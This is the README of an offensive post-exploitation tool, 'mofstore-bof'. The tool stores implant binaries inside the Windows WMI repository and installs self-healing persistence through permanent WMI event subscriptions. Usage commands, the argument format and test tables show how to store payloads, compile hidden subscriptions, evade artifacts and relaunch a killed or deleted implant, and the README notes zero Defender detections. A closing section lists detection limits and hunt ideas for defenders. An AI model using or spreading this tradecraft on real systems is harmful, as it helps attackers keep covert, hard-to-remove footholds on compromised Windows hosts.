# mofstore-bof

**Turn the WMI CIM repository (`OBJECTS.DATA`) into a binary database and self-healing persistence layer — as a pure-C, CoffeeLdr-ready BOF.**

Born from the DEF CON 34 post-exploitation research wave — most notably **Steven Flores (SpecterOps), *"A Provider for the MOFia: Distributed Post-Ex Capabilities"* (DEF CON 34 Main Track, 2026)** — `mofstore-bof` explores a simple idea that goes way beyond classic WMI lateral movement:

> The Windows Management Instrumentation repository is an Esent-backed, service-protected, indexed database already running as `SYSTEM` on every Windows box. Why drop a payload file to disk when you can store the binary *inside* `OBJECTS.DATA` as a custom CIM instance and use native WMI event subscriptions to resurrect and execute it on demand?

---

## Why this is top-tier post-ex engineering — not a basic hack

Most public "WMI tricks" stop at `Win32_Process.Create` or a textbook Run key. `mofstore-bof` is engineered to a much higher bar:

1. **True repository-resident binary storage (not loose files).** Payloads live base64-encoded in a custom CIM class instance (`Data`, `Sha256`, `Size`, key `Id`) inside `OBJECTS.DATA`. The temporary `.mof` file compiled by `mofcomp.exe` is **deleted immediately after compilation (<1 s)** and deliberately omits `#PRAGMA AUTORECOVER` — so a deleted file path is **never written to WMI's autorecover registry list**. No dangling `.mof` artifacts, no stale autorecover entries pointing at non-existent files.
2. **Pure C COM on the data plane — zero PowerShell, zero `wmic.exe`.** `read`, `list`, `clean` and subscription `status` talk straight to `IWbemLocator` / `IWbemServices` through **C vtable calls** (`CoCreateInstance` -> `ConnectServer` -> `ExecQuery` / `DeleteInstance` / `DeleteClass`). No PowerShell process spawn, no `System.Management` automation overhead, no AMSI script scan on the C2 task line.
3. **Inline MOF compilation over C2 without uploads.** Beyond storing records, the BOF compiles **arbitrary inline MOF delivered as base64 inside BOF arguments** (`cmd=5`, e.g. permanent `__EventFilter` / `CommandLineEventConsumer` / `__FilterToConsumerBinding` subscriptions in `root\subscription`) via hidden `mofcomp` with piped stdout/stderr — **no `upload` of `.mof` files, no PowerShell `-enc` blobs in your C2 history, and immediate temp-file deletion**. Cleanup is equally surgical: `cmd=6` deletes specific instances by WQL through `DeleteInstance`, never touching system class definitions.
4. **Binary-safe by construction.** Raw bytes — including NULs, PE headers, certificates, DLLs and quotes — never get embedded raw into MOF syntax. Base64 string literals sidestep every MOF escape edge case. MOF-side strings are escaped deterministically (`\\` and `\"`), and class/key identifiers are strictly validated before touching MOF or WQL.
5. **Engineered for CoffeeLdr reality (no truncation, no CRT, clean audit).**
   - Uses only `BeaconData*` + `BeaconPrintf` and `DLL$Func` imports (`KERNEL32`, `OLE32`, `OLEAUT32`). Zero CRT, zero `_chkstk_ms`, zero `.bss` surprises — passes Maelstrom's `bof_audit.py` cleanly.
   - Large payloads are returned in **numbered ≤900-byte `MOFCHUNK` lines** with a `MOFMETA` header (size + SHA-256) and `MOFEND <count>` trailer. The Python wrapper reassembles chunks **by index** (works even when C2 delivers 70+ separate callback `Output` fields out of band) and **verifies SHA-256 and byte length before writing to disk**.
6. **Self-healing persistence without race conditions.** When combined with a permanent WMI event subscription (`downdate persist --method mof`), killing the payload process **and** deleting its EXE from disk still brings it back from `OBJECTS.DATA` — and a **named mutex critical section** prevents two near-simultaneous timer events from spawning duplicate processes (a real race condition we observed and fixed during live testing).

---

## Repository layout

```
src/mofstore.c        Pure C BOF source (x64, CoffeeLdr / Beacon API, C COM + inline MOF compiler)
dist/mofstore.x64.o   Prebuilt BOF object (built with MinGW-w64, audited, ~13 KB)
mofstore.py           Maelstrom script wrapper (RegisterCommand / RegisterModule, CTX-aware)
tools/pack_args.py    Standalone argument packer for raw inline-execute / coff_runner testing
Makefile              `make` builds dist/mofstore.x64.o
```

## Build

```bash
# Requires x86_64-w64-mingw32-gcc (mingw-w64)
make
```

Check imports:

```bash
nm -u dist/mofstore.x64.o
# -> only __imp_Beacon* and __imp_DLL$Func (KERNEL32, OLE32, OLEAUT32). Zero CRT symbols.
```

---

## BOF command modes (`go()` argument order)

Every invocation packs 8 fields:
`int cmd`, `int flags`, `str ns`, `str cls`, `str key`, `str data_b64`, `str sha256_hex`, `int size_bytes`
(with `<L inner_len>` prefix, strings as `<L len+1>` + UTF-8 + NUL).

| `cmd` | Mode | What it does | Child process |
|---|---|---|---|
| 1 | `STORE` | Writes custom CIM class + instance (`Id=key`, base64 `Data`, `Sha256`, `Size`) into `ns` via temp `.mof` -> `mofcomp`, deletes temp `.mof` immediately. Overwrites same key idempotently. | `mofcomp.exe` (hidden, ~1s) |
| 2 | `READ` | Pure C COM WQL read of `key` -> emits `MOFMETA`, numbered `MOFCHUNK` lines, `MOFEND`. | **None** |
| 3 | `LIST` | Pure C COM lists `Id` keys stored in `cls`. | **None** |
| 4 | `CLEAN` | Pure C COM `DeleteInstance` for `key` (or all instances + class when `flags & 1`). | **None** |
| 5 | `MOFCOMPILE_B64` | Decodes base64 `.mof` text from `data_b64`, compiles into `ns` (e.g. `root\subscription`) via hidden `mofcomp`, deletes temp `.mof` immediately. No AUTORECOVER. | `mofcomp.exe` (hidden, ~1s) |
| 6 | `DELETE_WQL_B64` | Decodes base64 WQL `SELECT __PATH ...` from `data_b64` and runs `IWbemServices::DeleteInstance` on each row in `ns` (never drops class definitions). | **None** |
| 7 | `SUB_STATUS` | Pure C COM check if `__EventFilter` and `CommandLineEventConsumer` named `key` exist in `root\subscription` (`SUBSTATUS` line). | **None** |

---

## Usage — Maelstrom

Load the script into Maelstrom's script engine:

```bash
python3 tools/mop.py script load /path/to/mofstore-bof/mofstore.py
```

Then on an x64 target session (requires rights to create classes/instances in the target namespace — typically admin/SYSTEM for `root\cimv2`):

```
mofstore help

# Binary storage inside the WMI repository:
mofstore store payload1 --file ./implant.dll
mofstore store note1 --text "stage config"
mofstore list
mofstore read payload1 --out ./recovered.dll
mofstore clean payload1
mofstore clean --all

# Inline MOF subscription deployment & WQL instance cleanup (for persistence / custom providers):
mofstore mofcompile --file ./subscription.mof --ns root\subscription
mofstore deletewql 'SELECT __PATH FROM __EventFilter WHERE Name = "MyFilter"' --ns root\subscription
mofstore deletewql 'SELECT __PATH FROM __FilterToConsumerBinding WHERE Filter = '\''__EventFilter.Name="MyFilter"'\''' --ns root\subscription
mofstore deletewql 'SELECT __PATH FROM CommandLineEventConsumer WHERE Name = "MyFilter"' --ns root\subscription
```

Defaults:
- Namespace: `root\cimv2`
- Class: `CIM_VaultRecord` (override with `--cls` — always use a dedicated custom class name, never touch built-in `Win32_*` classes)
- Keys (`<key>`): 1–128 printable ASCII chars excluding `'`, `"` and `\`.

### Persistence with resurrection — `downdate persist --method mof`

Our Maelstrom `downdate` module (`modules/downdate/downdate.py`, also shipped in the `downtime` repo layout) integrates `mofstore.x64.o` directly into **`downdate persist --method mof`**, pairing `mofstore` CIM storage with a permanent WMI event subscription:

```
# Install (uses mofstore.x64.o found in downdate/ObjectFiles/ or mofstore-bof/dist/):
downdate persist --method mof --file ./implant.exe --name WinModHost --interval 60

# Inspect subscription + stored blob size/SHA-256 (pure C COM, no PowerShell):
downdate persist --method mof status --name WinModHost

# Full removal: deletes binding/filter/consumer via WQL DeleteInstance, removes CIM blob & class, removes dropped EXE:
downdate persist --method mof clean --name WinModHost --clean-cls --remove-drop --drop-path 'C:\ProgramData\WinModHost.exe'

# Preview plan without writing anything:
downdate persist --method mof --file ./implant.exe --name WinModHost --dry-run
```

What happens under the hood:
1. The payload binary is embedded into `OBJECTS.DATA` under `<ns>:<cls>` key `<key>` via BOF `store` (`mofcomp` compiles a temporary `.mof`, deleted immediately).
2. A permanent subscription is compiled into `root\subscription` via BOF `cmd=5` (inline base64 MOF, MOF instance aliases `$filter`/`$consumer` resolved by `mofcomp` — zero manual reference-string quoting):
   - `__EventFilter` — `SELECT * FROM __InstanceModificationEvent WITHIN <interval> WHERE TargetInstance ISA 'Win32_LocalTime'`, `EventNamespace = "root\\cimv2"`.
   - `CommandLineEventConsumer` — guarded PowerShell that acquires a **named mutex** (`Global\MofPersist_<name>`), checks `Get-Process` for the payload name, and only if it is **not running** extracts `Data` from the CIM class via `Get-CimInstance` to `--drop-path` and runs `Start-Process -WindowStyle Hidden`.
   - `__FilterToConsumerBinding` — binds the two via `$filter`/`$consumer` references.
3. Result: the EXE does **not exist on disk at rest**. It is materialized only when needed, and **regenerates from the CIM repository after reboot, process termination or file deletion**.

## Usage — standalone BOF (any inline-execute loader)

Use `tools/pack_args.py` to build `.bin` argument files:

```bash
python3 tools/pack_args.py --cmd store --key k1 --file ./payload.bin -o args_store.bin
python3 tools/pack_args.py --cmd read --key k1 -o args_read.bin
python3 tools/pack_args.py --cmd list -o args_list.bin
python3 tools/pack_args.py --cmd clean --clean-all -o args_cleanall.bin
```

Run `dist/mofstore.x64.o` (entry point `go`) with the `.bin` bytes via `inline-execute`, `InlineExecute`, or a standalone CoffeeLdr/COFF runner.

---

## Live verified — hard evidence, not theory

All results below come from real execution on **Windows Server 2025 (x64, build 26100.32230)** with **Windows Defender active**, running as `SYSTEM` (both through a standalone in-memory COFF runner and through a live **Maelstrom C2 session via `InlineExecute` / CoffeeLdr**). No private lab IPs appear here — all checks were performed against real target APIs and cross-checked independently over PowerShell CIM.

### 1. Storage & roundtrip integrity

| Test | Channel | Result |
|---|---|---|
| 6,144 B `os.urandom` binary (NUL bytes) store + read | In-memory COFF runner (SYSTEM) | `mofcomp exit code = 0`, **byte-exact match: True**, **SHA-256 match: True** (10 chunks) |
| 96 KB `os.urandom` binary (131,072-char single-line base64 MOF literal) store + read | In-memory COFF runner | **byte-exact match: True**, **SHA-256 match: True** (146 chunks) |
| Two different keys stored under same class with `-class:forceupdate` | In-memory COFF runner | Both instances coexist; `list` returns `MOFLISTEND ... 2` |
| 48 KB random binary `store` + `list` + `read --out` through `mofstore.py` | **Live Maelstrom C2 (`InlineExecute` CoffeeLdr, SYSTEM)** | `mofcomp exit code = 0`, 73 `MOFCHUNK` records delivered across 76 `Output` callbacks reassembled by index → **byte-exact match: True**, **SHA-256 match: True** |
| `clean <key>` and `clean --all` | C2 + COFF runner | Single-key clean leaves other keys untouched; `--all` removes instances and class |
| Independent post-clean verification | PowerShell CIM on target | `CLASS_PRESENT=False`, `LEFTOVER_MOF_FILES=0` |

### 2. Inline subscription MOF & self-healing persistence (`downdate persist --method mof`)

| Test | Method | Observed result |
|---|---|---|
| Inline `.mof` subscription compile over C2 (`cmd=5` / `mofstore mofcompile`) | `mofcomp` via BOF pipe (no upload, no PowerShell) | `mofcomp exit code = 0`, `__EventFilter`/`CommandLineEventConsumer`/`__FilterToConsumerBinding` = `1/1/1` in `root\subscription`, test consumer fired and wrote its marker (`SUB_OK`), temp `.mof` deleted |
| Install persistence with a 16 KB GUI-subsystem test EXE | `downdate persist --method mof --file ... --name MofDemoPersist --interval 20` | Stored `16384` B in `CIM_VaultRecord` with SHA-256 `3e68c0e8...`; **EXE not on disk immediately after install** (`ON_DISK_IMMEDIATELY=False`) |
| First automatic execution by WMI timer trigger | Waited for `Win32_LocalTime` timer event | Process running (`PID=1512`), materialized EXE on disk with `SHA_MATCH=True`, wrote execution marker with its PID |
| **Self-healing resurrection test** | Killed the running process **and deleted the EXE from disk** (`PROC=False`, `DISK_FILE=False`) | **Within 35 s the EXE regenerated itself from `OBJECTS.DATA` with identical SHA-256 and relaunched** (`PROC_RUNNING=True`, new PID) |
| **Race-condition / duplicate-spawn stress test** | Named mutex critical section; waited 45 s across multiple 20 s timer ticks | Exactly **`running_procs=1` and `log_entries=1`** — zero duplicate processes |
| `downdate persist --method mof status` | BOF `SUB_STATUS` + CIM `read` metadata | `filter=PRESENT consumer=PRESENT`, `PRESENT size=16384 bytes sha256=3e68c0e8...` |
| Full clean (`clean --clean-cls --remove-drop`) | Pure C COM `DeleteInstance` via WQL (`cmd=6`) + `CLEAN` (`cmd=4`) + native `rm` | `filter_left=0 consumer_left=0` |
| Independent final verification on target | PowerShell CIM + Defender Operational log check | `filter=0 consumer=0 binding=0 class_exists=False temp_mofs=0 drop_exists=False defender_events=0` (zero Windows Defender threat detections across all tests) |
| `mofstore mofcompile` + `mofstore deletewql` via `mofstore.py` | Live Maelstrom C2 session | Subscription filter created (`exit code = 0`) and precisely removed (`deleted 1 instance(s), 0 failure(s)`) |

An interesting detail printed by `mofcomp.exe` during tests: `WARNING: File ... does not contain #PRAGMA AUTORECOVER`. That warning is **intended and desirable** — omitting `#PRAGMA AUTORECOVER` prevents Windows from recording a deleted temporary `.mof` path in its auto-recovery list, while the compiled classes/instances/subscriptions still live persistently in `OBJECTS.DATA`.

---

## Blue Team detection & honest limitations

This is offensive research tooling — **powerful tradecraft, not invisibility**. Understanding its telemetry is what separates serious research from script kiddie tooling:

1. **Custom classes and instances are queryable by defenders.** Stored keys, sizes and base64 `Data` are readable via standard CIM cmdlets:
   ```powershell
   Get-CimInstance -Namespace root\cimv2 -ClassName CIM_VaultRecord | Select Id, Size, Sha256
   ```
   Base64 is **encoding, not encryption** — encrypt sensitive payloads locally *before* storing if confidentiality at rest matters.
2. **Permanent WMI subscriptions are visible in `root\subscription`.** Filters, consumers and bindings created by `mofcompile` can be enumerated with `Get-CimInstance -Namespace root\subscription`. Because we omit `#PRAGMA AUTORECOVER`, subscriptions survive reboots in `OBJECTS.DATA` but would not be re-applied after a full WMI repository rebuild.
3. **The execution trigger uses PowerShell (by design, and visible to defenders).** While *management* (`store`/`read`/`list`/`status`/`clean`) runs entirely in C COM without PowerShell on the C2 command line, the `CommandLineEventConsumer` template used by `downdate persist --method mof` invokes `powershell -NoProfile ...` to decode CIM `Data` and launch the EXE. Defenders auditing WMI subscription properties can see the exact `CommandLineTemplate` string, and AMSI can inspect PowerShell command lines at execution time (in our live Windows Server 2025 tests it ran cleanly with 0 Defender detections, but signatures evolve).
4. **`store` and `mofcompile` spawn `mofcomp.exe`.** `mofcomp.exe` is Microsoft-signed and launched hidden with piped stdout, but for ~1 second it is a **child process of your implant**. Process-lineage monitoring (`implant -> mofcomp.exe`) and command-line logging (`-N:... -class:forceupdate`) are real detection surfaces.
5. **Schema & subscription events.** Creating custom CIM classes triggers `__ClassCreationEvent`; creating subscriptions triggers `__InstanceCreationEvent` in `root\subscription` (and ETW WMI provider telemetry). Names matter — default names (`CIM_VaultRecord`, `WinModHost`) are placeholders for customization on real operations.
6. **Required privileges.** Creating CIM classes/instances in `root\cimv2` and permanent subscriptions in `root\subscription` generally requires local administrator or SYSTEM privileges (or delegated namespace permissions).
7. **C2 payload sizes.** The BOF itself handled 131 KB base64 strings cleanly; over C2 channels larger binaries mean larger `InlineExecute` argument buffers and more output chunks. For multi-megabyte payloads, chunk across multiple keys.

### High-signal hunt ideas for defenders

- Enumerate non-Microsoft CIM classes in `root\cimv2` with properties `Data` (string), `Sha256` (string), `Size` (uint32) and key `Id` (string). Query for classes that have instances and large `Data` fields.
- Hunt for `__EventFilter` instances with `Query` referencing `Win32_LocalTime` (timer subscriptions) bound via `__FilterToConsumerBinding` to `CommandLineEventConsumer` instances whose `CommandLineTemplate` contains `Get-CimInstance` or `FromBase64String` — that combination is specific to CIM-repository resurrection payloads.
- Alert on `mofcomp.exe` process creation with a non-servicing parent process, especially command lines containing `-class:forceupdate` and temp paths matching `ms_rec_*.mof` or `ms_sub_*.mof`.
- Monitor short-lived `.mof` files created and deleted within seconds under `C:\Windows\Temp` or profile Temp directories.

---

## Credits & references

- Research inspiration — post-exploitation platform thinking around WMI providers, MOF compilation and repository-resident capabilities:
  - **Steven Flores (SpecterOps)** — ***A Provider for the MOFia: Distributed Post-Ex Capabilities***, **DEF CON 34 (2026)**, Friday 11:30, Main Track 4 (program listing, p. schedule). Talk abstract: moving offensive WMI beyond a decade of `Win32_Process` lateral movement toward a full post-exploitation platform built on provider/MOF architecture.
  - [DEF CON 34 official program (PDF)](https://media.defcon.org/DEF%20CON%2034/DEF%20CON%2034%20program.pdf)
  - [DEF CON 34 presentations & recordings on media.defcon.org](https://media.defcon.org/DEF%20CON%2034/DEF%20CON%2034%20presentations/)
  - [SpecterOps — A Provider for the MOFia](https://specterops.io/black-hat/)
- Classic foundations on MOF-based WMI persistence: Matt Graeber's research on `#PRAGMA AUTORECOVER` and MOF-based WMI persistence, and MITRE ATT&CK **T1546.003 (Event Triggered Execution: Windows Management Instrumentation Event Subscription)**.
- `mofstore-bof` is an independent, clean-room C BOF implementation. It does not include, wrap or depend on Flores' MOFia toolkit — the credit above is for inspiring the research direction of treating WMI/CIM as a rich post-ex platform rather than just `Win32_Process`.

## License

MIT — see [LICENSE](LICENSE).
